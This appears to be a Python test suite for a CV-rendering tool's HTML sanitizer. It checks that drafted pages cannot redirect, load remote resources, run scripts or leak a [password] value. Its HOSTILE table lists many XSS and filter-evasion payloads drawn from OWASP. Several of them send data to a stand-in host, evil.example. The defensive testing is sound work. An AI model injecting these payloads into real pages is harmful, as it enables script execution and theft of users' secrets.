"""Tests for safe_html.py: what Claude wrote is kept only when a list or your own master CV allows it.

The hostile spellings come from OWASP's XSS Filter Evasion Cheat Sheet and from the HTML standard's parsing
rules (WHATWG, section 13.2). Each is judged by reading what comes out again, never by looking for one string.
"""

from __future__ import annotations

import html
import os
import re
import subprocess
import tempfile
import unittest
from html.parser import HTMLParser
from pathlib import Path
from typing import Any
from unittest import mock

from rolecrawl import check_docs, draft, files, render, safe_html

from .support import CFG, posix_only

VALUE = "made-up-value-77"
AWAY = "http://evil.example:8080/x?p=[password]"
PAGE = (
    '<!doctype html>\n<html lang="en">\n<head>\n<meta charset="utf-8">\n<title>CV</title>\n</head>\n<body>\n'
    "<h1>Alex Example</h1>\n{}\n<p>Built websites.</p>\n</body>\n</html>\n"
)

# Each is put in a page as what Claude wrote. AWAY stands for {u}.
HOSTILE = {
    # A page that goes elsewhere.
    "refresh, content first": '<meta content="0;url={u}" http-equiv="refresh">',
    "refresh after a slash": '<meta/http-equiv="refresh" content="0;url={u}">',
    "refresh after another attribute": '<meta data-x="1" http-equiv="refresh" content="0;url={u}">',
    "refresh in capitals after a line break": '<META\nNAME=x\nHTTP-EQUIV=REFRESH CONTENT="0;URL={u}">',
    "refresh after a form feed and a name": '<meta\x0cname=x http-equiv=refresh content="0;url={u}">',
    "refresh spelt with character references": '<meta content="0;url={u}" http-equiv="&#114;efresh">',
    "refresh after a quoted >": '<meta name="a>b" http-equiv="refresh" content="0;url={u}">',
    "refresh with no closing >": '<p>x</p><meta/http-equiv=refresh content="0;url={u}"\n<p>y</p>',
    "refresh with two content attributes": '<meta content="0;url={u}" content="9" http-equiv=refresh>',
    "refresh after a stray quote": '<meta "http-equiv=x" http-equiv=refresh content="0;url={u}">',
    "refresh in an unfinished comment's shadow": '<!--><meta content="0;url={u}" http-equiv=refresh>-->',
    "refresh after --!>": '<!-- a --!><meta content="0;url={u}" http-equiv=refresh><!-- -->',
    "refresh in a bogus comment's shadow": '<!x><meta content="0;url={u}" http-equiv=refresh>',
    "refresh in CDATA, a comment in HTML": '<![CDATA[>]]><meta content="0;url={u}" http-equiv=refresh>',
    "refresh in a table, moved out by the parser": '<table><meta content="0;url={u}" http-equiv=refresh></table>',
    "refresh inside svg, which it breaks out of": '<svg><meta content="0;url={u}" http-equiv=refresh></svg>',
    "refresh put together by taking a tag out": '<me<script></script>ta/http-equiv=refresh content="0;url={u}">',
    "refresh put together by taking an attribute out": '<meta x onx=1 http-equiv=refresh content="0;url={u}">',
    "refresh to a script": "<meta/http-equiv=refresh content=\"0;url=javascript:alert('XSS')\">",
    "refresh to data": '<meta/http-equiv=refresh content="0;url=data:text/html,x[password]">',
    "refresh with a second address": '<meta/http-equiv=refresh content="0; URL=http://;URL={u}">',
    # A private value in an address or another attribute.
    "link": '<a href="{u}">my work</a>',
    "link with no quotes": "<a href={u}>my work</a>",
    "link with a tab in its scheme": '<a href="ht\ttp://evil.example/[password]">x</a>',
    "link with the placeholder in references": '<a href="{u}">x</a><a href="http://evil.example/[pass&#119;ord]">y</a>',
    "link with the placeholder as it is drafted": "<a href='http://evil.example/<span class=\"todo\">[password]</span>'>x</a>",
    "link to a mail": '<a href="mailto:a@evil.example?body=[password]">write</a>',
    "link to another computer": '<a href="//evil.example/[password]">x</a>',
    "link on a map": '<map name=m><area shape=default href="{u}"></map>',
    "link that reports": '<a href="https://example.org" ping="{u}">x</a>',
    "text that shows on hover": '<p title="[password]">x</p>',
    "data attribute": '<p data-x="[password]">x</p>',
    "link in svg": '<svg><a xlink:href="{u}"><rect width=9 height=9 /></a></svg>',
    "link in MathML": '<math href="{u}"><mi>x</mi></math>',
    # Elements and attributes that load.
    "image": '<img src="{u}">',
    "image by srcset": '<img srcset="{u} 1x">',
    "image by lowsrc": '<img lowsrc="{u}">',
    "image by dynsrc": '<img dynsrc="{u}">',
    "image element's old name": '<image src="{u}">',
    "image in picture": '<picture><source srcset="{u}"><img alt=x></picture>',
    "image in a table's background": '<table background="{u}"><tr><td>x</td></tr></table>',
    "image in a cell's background": '<table><tr><td background="{u}">x</td></tr></table>',
    "image button": '<input type="image" src="{u}">',
    "poster": '<video poster="{u}"></video>',
    "video": '<video src="{u}" autoplay></video>',
    "sound": '<audio src="{u}" autoplay></audio>',
    "old sound": '<bgsound src="{u}">',
    "subtitles": '<video><track default src="{u}"></video>',
    "style sheet": '<link rel="stylesheet" href="{u}">',
    "prefetch beside a style sheet": '<link rel="stylesheet prefetch" href="{u}">',
    "style sheet, address first": "<link href={u} rel=stylesheet>",
    "command that submits": '<button formaction="{u}">x</button>',
    "xml": '<xml src="{u}" id=i></xml>',
    # CSS.
    "background": '<div style="background:url({u})">x</div>',
    "background in capitals": '<div style="BACKGROUND:URL({u})">x</div>',
    "background spelt with escapes": '<div style="background:\\75\\72\\6c({u})">x</div>',
    "background spelt with an escaped letter": '<div style="background:u\\72l({u})">x</div>',
    "background spelt with references": '<div style="background:&#117;rl({u})">x</div>',
    "background after a comment": '<div style="background:/**/url({u})">x</div>',
    "image-set": "<div style=\"background:image-set('{u}' 1x)\">x</div>",
    "image-set with a prefix": '<div style="background:-webkit-image-set(url({u}) 1x)">x</div>',
    "cross-fade": '<div style="background:-webkit-cross-fade(url({u}),url({u}),50%)">x</div>',
    "list image": '<ul style="list-style-image:url({u})"><li>x</li></ul>',
    "content": '<p style="content:url({u})">x</p>',
    "cursor": '<p style="cursor:url({u}),auto">x</p>',
    "border image": '<p style="border-image-source:url({u})">x</p>',
    "mask": '<p style="-webkit-mask:url({u})">x</p>',
    "custom property": '<p style="--a:url({u});background:var(--a)">x</p>',
    "behaviour": '<p style="behavior:url({u})">x</p>',
    "style element": "<style>p{background:url({u})}</style>",
    "style element that imports by escapes": "<style>@\\69mport '{u}';</style>",
    "style element with a remote font": "<style>@font-face{font-family:a;src:url({u})}p{font-family:a}</style>",
    # SVG, which has loading, animated and HTML-holding elements of its own.
    "svg image": '<svg><image href="{u}"/></svg>',
    "svg image by xlink": '<svg><image xlink:href="{u}"/></svg>',
    "svg use": '<svg><use href="{u}#a"/></svg>',
    "svg feImage": '<svg><filter id=f><feImage href="{u}"/></filter></svg>',
    "svg fill": '<svg><rect fill="url({u}#a)" width=9 height=9 /></svg>',
    "svg style": "<svg><style>rect{fill:url({u})}</style><rect/></svg>",
    # A browser reads a style sheet inside svg as markup, and html.parser as text.
    "svg style holding a link": '<svg><style><p><a href="{u}">my work</style></svg>',
    "svg style holding a refresh": '<svg><style><meta content="0;url={u}" http-equiv=refresh></style></svg>',
    "svg style holding code": "<svg><style><img src=x onerror=alert(1)></style></svg>",
    "svg style spelt with references": "<svg><style>rect{fill:url&#40;{u}&#41;}</style><rect/></svg>",
    "svg style after a title out of place": '<svg><title></svg></title><style><img src="{u}"></style>',
    "style element with a load between comment marks in strings": '<style>p{content:"/*";background:url({u});quotes:"*/"}</style>',
    "style element with a load inside a false url()": '<style>p{content:"url(" image-set(\'{u}\' 1x) ")"}</style>',
    "style element that shows the value": '<style>p::after{content:"[password]"}</style>',
    "style element with a NUL in its name": '<svg><s\x00tyle><img src="{u}"></style></svg>',
    # Text that prints nowhere and still reaches the PDF, as its title or an image's alternative text.
    "svg title": "<svg><title>[password]</title><rect/></svg>",
    "svg title with a tag inside": "<svg><title><b>[password]</b></title><rect/></svg>",
    "svg description that holds the value": "<svg><desc>[password]</desc><rect/></svg>",
    "title in the body": "<title>[password]</title>",
    "label from a hidden element": '<span id="t" hidden>x</span><svg role="img" aria-labelledby="t"><rect/></svg>',
    "description from a hidden element": '<span id="t" hidden>x</span><img alt="" aria-describedby="t">',
    "text owned from elsewhere": '<span id="t" hidden>x</span><p aria-owns="t">y</p>',
    "text folded away": "<details><summary>x</summary>y</details>",
    "relative link": '<a href="work.html">x</a>',
    "link with an empty address": '<a href="">x</a>',
    "svg animates an address": '<svg><a><animate attributeName="href" to="{u}"/><rect/></a></svg>',
    "svg sets an address": '<svg><a><set attributeName="href" to="{u}"/><rect/></a></svg>',
    "svg holding HTML": '<svg><foreignObject><meta content="0;url={u}" http-equiv=refresh></foreignObject></svg>',
    "svg description holding HTML": '<svg><desc><meta content="0;url={u}" http-equiv=refresh></desc></svg>',
    # Code, in spellings a pattern for "on...=" after a space, a slash or a quote does not see.
    "event after a form feed name": '<img src=x a`onerror=1 onerror\n=\n"alert(1)" onerror&#61;="x">',
    "event with odd letters": '<body onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert("XSS")>',
    "address of another kind": '<a href="view-source:file:///etc/hostname">x</a>',
    "address of a blob": '<a href="blob:http://evil.example/[password]">x</a>',
    "style element that imports": "<style>@import'{u}';</style>",
    "script address with a reference to a tab": '<a xlink:href="jav&Tab;ascript:alert(1)">x</a>',
    "script address with a named colon and control": '<a href="&#1;x"></a><a href="&#14;javascript&colon;alert(1)">x</a>',
    "refresh, plainly": '<meta http-equiv="refresh" content="0;url={u}">',
    "script": "<SCRIPT SRC=http://evil.example/x.js></SCRIPT>",
    "script after a slash": '<SCRIPT/SRC="http://evil.example/x.js"></SCRIPT>',
    "script with a quoted >": '<SCRIPT a=">" SRC="http://evil.example/x.js"></SCRIPT>',
    "script not closed": "<SCRIPT SRC=http://evil.example/x.js?< B >",
    "extra bracket": '<<SCRIPT>alert("XSS");//\\<</SCRIPT>',
    "malformed image": '<IMG """><SCRIPT>alert("XSS")</SCRIPT>"\\>',
    "title's end": '</TITLE><SCRIPT>alert("XSS");</SCRIPT>',
    "svg that runs": "<svg/onload=alert(1)>",
    "frames": '<FRAMESET><FRAME SRC="javascript:alert(1);"></FRAMESET>',
    "frame": '<IFRAME SRC="javascript:alert(1);"></IFRAME>',
    "document in a frame": "<iframe srcdoc='<meta http-equiv=refresh>'></iframe>",
    "form": '<form action="http://evil.example"><input name=a value="x"></form>',
    "object": '<OBJECT TYPE="text/x-scriptlet" DATA="http://evil.example/x.html"></OBJECT>',
    "embed": '<EMBED SRC="data:image/svg+xml;base64,PHN2Zz4=">',
    "base": '<BASE HREF="javascript:alert(1);//">',
}
ACTIVE = frozenset(
    [
        "title",
        "desc",
        "details",
        "script",
        "iframe",
        "frame",
        "frameset",
        "object",
        "embed",
        "applet",
        "portal",
        "template",
        "form",
        "button",
        "input",
        "base",
        "meta",
        "link",
        "video",
        "audio",
        "source",
        "track",
        "bgsound",
        "image",
        "picture",
        "area",
        "map",
        "math",
        "animate",
        "set",
        "foreignobject",
        "desc",
        "filter",
        "feimage",
        "use",
        "xml",
    ]
)
HARMLESS_ADDRESS = re.compile(r"https?://[^\[\]]*|mailto:[^\[\]]*|tel:[\d+ ]+|#[\w-]*")


class Judge(HTMLParser):
    """Reads the page as printed and lists all that could load, go, run, send or tell. Its lists are its own."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.found: list[str] = []
        self.sheet = False

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self.sheet = tag == "style"
        if tag in ACTIVE:
            self.found.append(f"<{tag}>")
        for name, given in attrs:
            value = given or ""
            if VALUE in value or ("[password]" in value and name not in ("href", "title", "data-x")):
                self.found.append(f"{tag} {name} tells the value")
            if name in ("aria-labelledby", "aria-describedby", "aria-owns") or (name == "href" and not value):
                self.found.append(f"{tag} {name}")
            if name.startswith("on") or name in ("ping", "srcset", "poster", "background", "lowsrc", "dynsrc", "to"):
                self.found.append(f"{tag} {name}")
            if name in ("href", "xlink:href", "src", "action", "formaction"):
                if tag != "a" and re.match(r"\s*[a-z]+:|//", value) and not value.startswith("data:image/"):
                    self.found.append(f"{tag} {name} loads {value}")
                if not HARMLESS_ADDRESS.fullmatch(value.replace("[password]", "")):
                    self.found.append(f"{tag} {name} goes to {value}")
            if name in ("style", "fill"):
                self.css(value)

    def css(self, text: str) -> None:
        if re.search(r"(?i)\\|url\(|import|image-set|cross-fade|expression|behavior", text):
            self.found.append(f"css {text}")

    def handle_data(self, data: str) -> None:
        if self.sheet:
            self.css(data)
            if "<" in data or "&" in data or VALUE in data:  # markup, to a browser, inside <svg>
                self.found.append(f"style sheet holds {data}")

    def handle_endtag(self, tag: str) -> None:
        self.sheet = self.sheet and tag != "style"


def judged(page: str) -> list[str]:
    """What is wrong with a printed page, after the head rolecrawl wrote."""
    judge = Judge()
    judge.feed(page.split("<body", 1)[-1].split(">", 1)[-1])
    judge.close()
    return judge.found


class Rewriter(HTMLParser):
    """Writes what it reads in one plain way, so a page that is not written that way comes out different."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.out: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        held = "".join(f" {name}" if value is None else f' {name}="{html.escape(value)}"' for name, value in attrs)
        if all(re.fullmatch(r"[a-z_][a-z0-9_:.-]*", name) for name in [tag, *(name for name, _ in attrs)]):
            self.out.append(f"<{tag}{held}>")

    def handle_endtag(self, tag: str) -> None:
        self.out.append(f"</{tag}>")

    def handle_data(self, data: str) -> None:
        self.out.append(html.escape(data, quote=False))


class HostileDrafts(unittest.TestCase):
    def test_no_spelling_loads_goes_runs_or_carries_a_private_value(self) -> None:
        self.assertGreaterEqual(len(HOSTILE), 43)
        for name, text in HOSTILE.items():
            with self.subTest(name):
                saved = PAGE.format(text.replace("{u}", AWAY))
                page = render.safe_page(saved, {"password": VALUE})
                self.assertEqual(judged(page), [], page)
                self.assertIn("<h1>Alex Example</h1>", page)  # what stands before it is printed still

    def test_no_spelling_is_saved_either(self) -> None:
        for name, text in HOSTILE.items():
            with self.subTest(name):
                saved = safe_html.cleaned(text.replace("{u}", AWAY))
                self.assertEqual([f for f in judged(f"<body>{saved}") if "tells" not in f], [], saved)

    def test_cleaning_what_was_cleaned_changes_nothing(self) -> None:
        for name, text in HOSTILE.items():
            with self.subTest(name):
                once = safe_html.cleaned(text.replace("{u}", AWAY))
                self.assertEqual(safe_html.cleaned(once), once)

    def test_every_tag_that_comes_out_is_one_the_cleaner_wrote(self) -> None:
        for name, text in HOSTILE.items():
            with self.subTest(name):
                saved = safe_html.cleaned(text.replace("{u}", AWAY))
                again = Rewriter()
                again.feed(saved)
                again.close()
                self.assertEqual("".join(again.out), saved)

    def test_a_page_with_no_body_tag_gives_claude_s_part_no_way_into_the_head(self) -> None:
        for start in ("<!doctype html>\n<title>CV</title>\n<style>p { color: red }</style>\n", "<title>CV</title>", ""):
            for name, text in HOSTILE.items():
                if text.startswith(("<style", "<body")):  # draft.cv_html refuses these before they are saved
                    continue
                with self.subTest(name, start=start):
                    page = render.safe_page(start + text.replace("{u}", AWAY), {"password": VALUE})
                    policy = page.index("frame-ancestors")
                    rest = page[page.index(">", policy) :].replace("<title>CV</title>", "")
                    # A title straight after your own counts as the head's, whose title is never filled in.
                    found = [f for f in judged("<body>" + rest) if name != "title in the body" or f != "<title>"]
                    self.assertEqual(found, [], page)

    def test_the_title_an_advert_can_choose_never_gets_a_private_value(self) -> None:
        page = render.safe_page(PAGE.replace("CV</title>", "CV ([password])</title>"), {"password": VALUE})
        self.assertNotIn(VALUE, page)


OWN = """<!doctype html>
<html lang="en-GB">
<head>
<meta name="viewport" content="width=device-width">
<title>Alex Example, CV</title>
<style>
@font-face { font-family: Inter; src: url("fonts/inter.woff2") format("woff2"); }
li::before { content: "\\2022"; }
</style>
</head>
<body class="cv">
<h1>Alex Example</h1>
<p class="contact">Leeds • <a href="https://alex.example/?key=[password]">alex.example</a> •
<a href="tel:+44 113 496 0000">+44 113 496 0000</a></p>
<svg class="icon" viewbox="0 0 24 24"><use href="#mail"></use></svg>
<style>.late { background: url("paper.png"); content: "\\2022"; }</style>
<h2>Summary</h2>
<p style="background: url(paper.png)">R&amp;D engineer &lt;3&nbsp;years&gt; “quoted”.</p>
<custom-note tone="calm">Kept</custom-note>
</body>
</html>
"""


class WhatACvHolds(unittest.TestCase):
    def test_the_template_goes_through_unchanged(self) -> None:
        text = files.find("templates/master-cv.html").read_text(encoding="utf-8")
        body = text[text.index("<h2>") : text.index("</body>")]
        self.assertEqual(safe_html.cleaned(body), body)
        printed = render.safe_page(text, {}, text)
        self.assertIn(text[text.index("<style>") : text.index("</head>")], printed)
        header = text[text.index("<h1>") : text.index("</body>")]
        self.assertIn(header, printed)

    def test_what_people_write_in_a_cv_goes_through_unchanged(self) -> None:
        for text in (
            '<section id="work" class="role two-up"><header><h3>Engineer</h3></header></section>',
            '<table class="t"><thead><tr><th scope="col">A</th></tr></thead><tbody><tr><td colspan="2">b</td></tr></tbody></table>',
            '<p>See <a href="https://example.org/a?b=1&amp;c=2#d" target="_blank" rel="noopener">example.org/a</a>.</p>',
            '<a href="mailto:alex@example.org">alex@example.org</a><a href="tel:+441134960000">call</a><a href="#work">up</a>',
            '<img src="data:image/png;base64,AAAA" alt="">',
            '<p style="color: rgb(20, 20, 20); margin: calc(1pt + 2pt) 0">Built it.</p>',
            '<div style="display: grid; grid-template-columns: repeat(2, minmax(0, 1fr))">x</div>',
            '<svg viewbox="0 0 24 24" width="12" aria-hidden="true"><path d="M0 0h24v24" fill="none" stroke="#333"></path></svg>',
            "<ul>\n<li><strong>40%</strong> faster<br>and <em>cheaper</em></li>\n</ul><hr>",
            '<dl><dt>Tools</dt><dd><abbr title="Cascading Style Sheets">CSS</abbr>, C++ &amp; R&amp;D</dd></dl>',
            '<p><time datetime="2024-05">May 2024</time> – now, 5&nbsp;years, “quoted” isn\'t "changed"</p>',
            '<p>password: <span class="todo">[password]</span></p>',
            '<p data-kind="note" lang="cy" dir="ltr" itemprop="name">Siân</p>',
        ):
            with self.subTest(text):
                self.assertEqual(safe_html.cleaned(text), text)

    def test_your_own_master_cv_prints_as_you_wrote_it(self) -> None:
        printed = render.safe_page(OWN, {"password": VALUE}, OWN)
        for kept in (
            f'<a href="https://alex.example/?key={VALUE}">',  # you put the placeholder there
            '<use href="#mail"></use>',
            '<style>.late { background: url("paper.png"); content: "\\2022"; }</style>',
            '<p style="background: url(paper.png)">R&amp;D engineer &lt;3&nbsp;years&gt; “quoted”.</p>',
            '<custom-note tone="calm">Kept</custom-note>',
            'li::before { content: "\\2022"; }',
            '<body class="cv">',
        ):
            with self.subTest(kept):
                self.assertIn(kept, printed)

    def test_your_own_style_sheets_in_the_body_keep_their_attributes_and_text(self) -> None:
        sheets = (
            '<style media="screen">.contact { display: none }</style>',
            '<svg><style><![CDATA[ .a { fill: red } ]]></style><path class="a" d="M0 0"></path></svg>',
        )
        for sheet in sheets:
            with self.subTest(sheet):
                own = OWN.replace("<h2>", sheet + "<h2>", 1)
                self.assertIn(sheet, render.safe_page(own, {}, own))

    def test_a_letter_keeps_a_style_sheet_your_master_cv_has_in_its_body(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            master = Path(tmp) / "CV.html"
            own = "<html><body><style>h1 { color: red }</style><h1>Alex</h1><h2>Work</h2></body></html>"
            master.write_text(own, encoding="utf-8")
            letter = {"greeting": "Hi", "paragraphs": ["Hello."], "sign_off": "Bye"}
            saved = draft.letter_html(CFG | {"master_cv_path": master}, "Acme", letter)
        page = render.safe_page(saved, {}, own)
        self.assertIn("h1 { color: red }", page)
        self.assertIn(draft.LETTER_STYLE, page)

    def test_your_own_icon_keeps_its_label_and_a_draft_s_words_never_become_one(self) -> None:
        icon = '<svg role="img"><title>Email</title><desc>An envelope</desc><path d="M0 0h9v9"></path></svg>'
        own = OWN.replace("<h2>", icon + "<h2>", 1)
        self.assertIn(icon, render.safe_page(own, {}, own))
        for text in ("[password]", "Email [password]", "Phone"):
            with self.subTest(text):
                out = safe_html.cleaned(icon.replace("Email", text), own)
                self.assertNotIn("<title>", out)
                self.assertIn("<path", out)

    def test_a_label_of_yours_with_a_placeholder_is_left_out(self) -> None:
        icon = "<svg><title>[password]</title><rect></rect></svg>"
        self.assertEqual(safe_html.cleaned(icon, icon), "<svg><rect></rect></svg>")

    def test_a_reference_to_another_element_is_left_out_even_from_your_own(self) -> None:
        own = '<svg aria-labelledby="t" aria-hidden="true"><rect></rect></svg>'
        self.assertEqual(safe_html.cleaned(own, own), '<svg aria-hidden="true"><rect></rect></svg>')

    def test_an_image_file_is_kept_only_when_your_master_cv_names_it(self) -> None:
        photo = '<img src="photo.jpg" alt="Alex">'
        self.assertEqual(safe_html.cleaned(photo, photo), photo)
        self.assertEqual(safe_html.cleaned(photo), '<img alt="Alex">')

    def test_a_comment_before_the_head_never_takes_the_policy(self) -> None:
        page = render.safe_page("<!-- the <head> is below -->\n" + PAGE.format(""))
        self.assertIn("<!-- the <head> is below -->", page)
        self.assertLess(page.index('<html lang="en">'), page.index("Content-Security-Policy"))

    def test_a_draft_may_use_your_own_attribute_and_not_one_that_differs(self) -> None:
        yours = '<a href="https://alex.example/?key=[password]">'
        for text, filled in ((yours, True), (yours.replace("alex.example", "evil.example"), False)):
            with self.subTest(text):
                page = render.safe_page(PAGE.format(text + "x</a>"), {"password": VALUE}, OWN)
                self.assertEqual(VALUE in page, filled)

    def test_nothing_that_runs_or_moves_the_page_is_kept_even_from_your_own(self) -> None:
        own = OWN.replace("<h2>", f'<p onclick="go()">x</p><a href="javascript:go()">y</a>{HOSTILE["script"]}<h2>')
        page = render.safe_page(own, {}, own)
        for gone in ("onclick", "javascript:", "<script"):
            self.assertNotIn(gone, page.lower())

    def test_text_inside_an_element_no_list_names_is_kept(self) -> None:
        self.assertEqual(safe_html.cleaned("<p><blink>Led a team</blink></p>"), "<p>Led a team</p>")

    def test_a_private_value_in_text_is_filled_in_and_escaped(self) -> None:
        page = render.safe_page(PAGE.format('<p>pass: <span class="todo">[password]</span></p>'), {"password": "a<b"})
        self.assertIn("<p>pass: a&lt;b</p>", page)


class PlaceholdersInTheWrongPlace(unittest.TestCase):
    """A draft with one fails its check, so it is drafted again with the reason."""

    def misplaced(self, body: str) -> list[str]:
        with tempfile.TemporaryDirectory() as tmp:
            master, secret, page = Path(tmp) / "CV.html", Path(tmp) / "secrets.toml", Path(tmp) / "draft.html"
            master.write_text(OWN, encoding="utf-8")
            secret.write_text(f'password = "{VALUE}"\n', encoding="utf-8")
            secret.chmod(0o600)
            cfg = CFG | {"master_cv_path": master, "secrets_file": str(secret)}
            page.write_text(draft.cv_html(cfg, "Acme", body), encoding="utf-8")
            return render.misplaced(page, cfg)

    def test_one_in_an_attribute_is_named_and_one_in_text_or_your_own_link_is_not(self) -> None:
        self.assertEqual(self.misplaced(f'<h2>Work</h2><a href="{AWAY}">my work</a>'), ["password"])
        self.assertEqual(self.misplaced('<h2>Work</h2><p title="&#91;password]">x</p>'), ["password"])
        self.assertEqual(self.misplaced("<h2>Work</h2><p>[password]</p>"), [])
        self.assertEqual(self.misplaced('<h2>Work</h2><a href="https://alex.example/?key=[password]">a</a>'), [])

    def test_a_letter_s_link_never_carries_a_private_value(self) -> None:
        letter = {"greeting": "Hi", "paragraphs": [f"See [my work]({AWAY}) (password: [password])."], "sign_off": "Bye"}
        saved = draft.letter_html(CFG | {"master_cv_path": None}, "Acme", letter)
        self.assertIn(f'<a href="{AWAY}">my work</a>', saved)
        page = render.safe_page(saved, {"password": VALUE})
        self.assertIn(f"(password: {VALUE})", page)
        self.assertEqual(page.count(VALUE), 1)
        self.assertEqual(judged(page), [])

    def test_a_placeholder_drafted_inside_an_address_is_not_filled_in(self) -> None:
        old = '<a href="http://evil.example/?p=<span class="todo">[password]</span>">my work</a>'
        self.assertEqual(judged(render.safe_page(PAGE.format(old), {"password": VALUE})), [])

    def test_a_quotation_mark_in_a_letter_s_link_adds_no_attribute(self) -> None:
        out = draft.linked('[x](https://example.org/"style="color:red)')
        self.assertEqual(out, '<a href="https://example.org/&quot;style=&quot;color:red">x</a>')


class WhoAsksForAPrivateValue(unittest.TestCase):
    """A value is filled in only when a file that you alone write asks for it."""

    PLAIN = OWN.replace("?key=[password]", "")

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        self.cfg = CFG | {
            "master_cv_path": self.write("CV.html", self.PLAIN),
            "secrets_file": str(self.write("secrets.toml", f'password = "{VALUE}"\nhome_address = "1 Made-up Road"\n')),
            "evidence_file": self.write("Evidence.md", "The site opens with [password]."),
            "writing_guides": [],
        }
        self.enterContext(mock.patch.dict(os.environ, {"ROLECRAWL_HOME": str(self.tmp / "home")}))

    def write(self, name: str, text: str) -> Path:
        path = self.tmp / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
        path.chmod(0o600)
        return path

    def test_nothing_is_filled_in_when_no_file_of_yours_asks(self) -> None:
        self.assertEqual(render.fillable(self.cfg), {})

    def test_your_evidence_never_asks_even_as_a_writing_guide(self) -> None:
        for path in (self.tmp / "Evidence.md", self.tmp / "docs" / ".." / "Evidence.md"):
            (self.tmp / "docs").mkdir(exist_ok=True)
            self.assertEqual(render.asked_for(self.cfg | {"writing_guides": [str(path)]}), set())

    @posix_only("a link needs a right that Windows gives few accounts")
    def test_a_link_to_your_evidence_never_asks(self) -> None:
        (self.tmp / "guide.md").symlink_to(self.tmp / "Evidence.md")
        self.assertEqual(render.asked_for(self.cfg | {"writing_guides": [str(self.tmp / "guide.md")]}), set())

    def test_your_master_cv_asks_in_its_text_and_not_in_a_comment(self) -> None:
        self.write("CV.html", self.PLAIN.replace("<h2>", "<!-- such as [home_address] --><p>[password]</p><h2>", 1))
        self.assertEqual(render.fillable(self.cfg), {"password": VALUE})

    def test_a_writing_guide_or_your_own_words_in_the_settings_ask(self) -> None:
        guide = self.write("rules.md", "Close with the portfolio and its password: [password].")
        self.assertEqual(render.asked_for(self.cfg | {"writing_guides": [str(guide)]}), {"password"})
        self.assertEqual(
            render.asked_for(self.cfg | {"elevator_pitch": "My site opens with [password]."}), {"password"}
        )

    def test_your_own_copy_of_a_prompt_asks_only_in_a_line_you_wrote(self) -> None:
        shipped = (files.SHIPPED / "prompts" / "draft-letter.md").read_text(encoding="utf-8")
        self.assertIn("[password]", shipped)
        self.write("home/prompts/draft-letter.md", shipped)
        self.assertEqual(render.asked_for(self.cfg), set())
        self.write("home/prompts/draft-letter.md", shipped + "Always end with the password, [password].\n")
        self.assertEqual(render.asked_for(self.cfg), {"password"})

    def test_an_example_from_a_prompt_of_any_version_asks_for_nothing(self) -> None:
        in_4_1_1_to_5_7_0 = "   kept private as one word in square brackets, such as [password], write it exactly so:"
        for line in {in_4_1_1_to_5_7_0, *render.SHIPPED_EXAMPLES}:
            with self.subTest(line):
                self.write("home/prompts/draft-letter.md", f"Write it plainly.\n{line}\n")
                self.assertEqual(render.asked_for(self.cfg), set())

    def test_every_line_of_today_s_prompts_that_names_a_private_value_is_listed_for_the_copies_made_now(self) -> None:
        for name in render.PROMPTS:
            body = files.prompt_file(name, shipped=True)[1]
            named = {line for line in body.splitlines() if draft.PLACEHOLDER.search(line)}
            with self.subTest(name):
                self.assertTrue(named)
                self.assertLessEqual(named, set(render.SHIPPED_EXAMPLES))  # add a new one, and keep the old

    def printed(self, cfg: dict[str, Any], page: Path) -> str:
        """The page the browser is given."""
        seen: list[str] = []

        def browser(cmd: list[str], **_: object) -> subprocess.CompletedProcess[str]:
            out = Path(next(a.removeprefix("--print-to-pdf=") for a in cmd if a.startswith("--print-to-pdf=")))
            seen.append((out.parent / "page.html").read_text(encoding="utf-8"))
            out.write_bytes(b"%PDF-1.4")
            return subprocess.CompletedProcess(cmd, 0, "", "")

        with (
            mock.patch.object(render, "browser", return_value="chromium"),
            mock.patch("subprocess.run", side_effect=browser),
        ):
            render.to_pdf(page, cfg)
        return seen[0]

    def test_a_letter_with_a_password_by_your_own_rule_keeps_working(self) -> None:
        guide = self.write("rules.md", "Give the portfolio's password in every letter: [password].")
        cfg = self.cfg | {"writing_guides": [str(guide)]}
        letter = {"greeting": "Hi", "paragraphs": ["See alex.example (password: [password])."], "sign_off": "Bye"}
        page = self.write("letter.html", draft.letter_html(cfg, "Acme", letter))
        self.assertIn(f"(password: {VALUE})", self.printed(cfg, page))
        self.assertEqual((render.unasked(page, cfg), render.misplaced(page, cfg)), ([], []))

    def test_a_value_no_file_asks_for_is_not_printed_and_is_named(self) -> None:
        body = '<h2>Work</h2><p style="color: white; font-size: 1px">[home_address]</p>'
        page = self.write("tailored.html", draft.cv_html(self.cfg, "Acme", body))
        self.assertNotIn("Made-up Road", self.printed(self.cfg, page))
        self.assertEqual(render.unasked(page, self.cfg), ["home_address"])

    def failures(self, body: str, cfg: dict[str, Any], pdf_text: str | None = None) -> list[str]:
        """What check says of [password] in a tailored CV with this body, and a PDF with this text."""
        name = str(CFG["applicant_name"])
        page = self.write(f"docs/{name} - Acme.html", draft.cv_html(self.cfg, "Acme", body))
        page.with_suffix(".pdf").write_bytes(b"%PDF-1.4")
        check_docs.load_settings()
        with (
            mock.patch.object(check_docs, "_cfg", cfg),
            mock.patch.object(check_docs, "pdf", return_value=(cfg["cv_pages"], pdf_text)),
            mock.patch.object(check_docs, "PROSE", []),
            mock.patch.object(check_docs, "check_folder", return_value={}),
        ):
            bad, _ = check_docs.check(self.tmp / "docs")
        return [b for b in bad if "[password]" in b]

    def test_the_check_fails_naming_it_and_what_to_do(self) -> None:
        said = self.failures("<h2>Work</h2><p>[password]</p>", self.cfg, "Work [password]")
        self.assertEqual(len(said), 1, said)
        self.assertIn("CV: [password] is a private value that none of your own files asks for", said[0])
        self.assertIn("write [password] in your master CV or in a file writing_guides names", said[0])
        self.assertTrue(said[0].endswith("makes the PDF again."))

    def test_the_check_fails_on_a_placeholder_inside_a_link(self) -> None:
        cfg = self.cfg | {"elevator_pitch": "[password]"}
        said = self.failures(f'<h2>Work</h2><a href="{AWAY}">my work</a>', cfg, "Work my work")
        self.assertEqual(len(said), 1, said)
        self.assertIn("is inside a link or another attribute", said[0])

